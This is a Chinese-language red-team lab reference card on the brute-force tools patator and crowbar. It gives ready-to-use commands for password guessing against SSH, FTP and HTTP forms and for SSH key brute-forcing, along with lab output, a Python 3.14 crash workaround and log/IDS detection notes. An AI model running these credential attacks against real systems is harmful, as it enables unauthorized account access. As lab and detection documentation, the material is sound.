# patator 与 crowbar（R-TOOL-04）

- 适用系统与版本：Linux；实测 patator 1.1.0（Python 3.14）、crowbar 0.4.2（Kali Rolling 2026.3，WSL2）。
- 占位符：`<HOST>`、`<PORT>`、`<USER>`、`<PASSWORDS>`、`<KEY>`。
- 证据状态：靶场实测（`work/redteam/lab-20261230/raw/run4.txt`、`run4b.txt`、`run5.txt`）。

## patator 基本用法

```bash
# 模块名即协议名；密码从文件读并占位 FILE0，0= 给变量值表；-x ignore 过滤掉预期失败
patator ssh_login host=<HOST> port=<PORT> user=<USER> password=FILE0 0=<PASSWORDS> --threads=1 -x ignore:mesg='Authentication failed.'
patator ftp_login host=<HOST> port=<PORT> user=<USER> password=FILE0 0=<PASSWORDS> --threads=1
# HTTP 表单：url/method/body，body 里用 FILE0
patator http_fuzz url=http://<HOST>:<PORT><PATH> method=POST body="username=<USER>&password=FILE0" 0=<PASSWORDS> --threads=1
```

实测输出（`run5.txt` 6–7、14–17、24–27、34–37 行）：

- ssh：`0     31     0.077 | <PASSWORD> | 3 | SSH-2.0-OpenSSH_10.6p1 Debian-1`，`Hits/Done/Skip/Fail/Size: 1/3/0/0/3`（`-x` 过滤了报 `Authentication failed.` 的失败项）。
- ftp：`530 22 ... Authentication failed.` 与 `230 17 ... Login successful.`。
- http 表单（失败 200 + 8 字节正文，成功 200 + 16 字节正文）：按 `size:clen` 列比较 `180:8` 与 `189:16` 区分命中；失败返回 401 的接口则是 `401 190:8` 与 `200 189:16`。

## Python 3.14/WSL 下的 forkserver 故障

本机默认多进程启动方式是 `forkserver`，patator 子进程报：

```
File "/usr/lib/python3.14/multiprocessing/synchronize.py", line 117, in __setstate__
    self._semlock = _multiprocessing.SemLock._rebuild(*state)
FileNotFoundError: [Errno 2] No such file or directory
... Hits/Done/Skip/Fail/Size: 0/0/0/0/1
```

（`run4.txt` 1–22 行；`run4b.txt` 32–53 行，`--threads=1` 同样失败。）修复：在调用前强制 fork 启动方式，再调用 patator 入口：

```bash
python3 -c "import multiprocessing; multiprocessing.set_start_method('fork', force=True); from patator.patator import cli; cli()" ssh_login host=<HOST> port=<PORT> user=<USER> password=FILE0 0=<PASSWORDS>
```

实测该方式下三个模块全部正常（`run5.txt`）。若环境不发作，直接 `patator <module> ...` 即可。

## crowbar

```bash
# -b sshkey 密钥爆破；-s 必须是 CIDR 写法（127.0.0.1/32），单写 IP 会报错
crowbar -b sshkey -s <HOST>/32 -p <PORT> -u <USER> -k <KEY>
```

实测（`run5.txt` 43、51 行）：命中 `SSH-SUCCESS: 127.0.0.1:2222 - labuser:<KEY>`；错密钥输出 `No results found...`。`run4.txt` 58 行：`-s 127.0.0.1` 报 `Invalid IP Address! Please use IP/CIDR notation <192.168.37.37/32, 192.168.1.0/24>`。

## 对应检测观测

- ssh/sshkey 成功登录对应 sshd `Accepted publickey`；密钥爆破与口令爆破的失败轨迹相同（`Failed publickey`）。
- patator 的请求频率由 `--threads` 控制，默认较高，容易在 IDS 上形成爆破特征。

## 来源与许可

- patator 1.1.0（lanjelot），GPL-2.0；crowbar 0.4.2，GPL-3.0；原始输出 `work/redteam/lab-20261230/raw/run4*.txt`、`raw/run5.txt`。
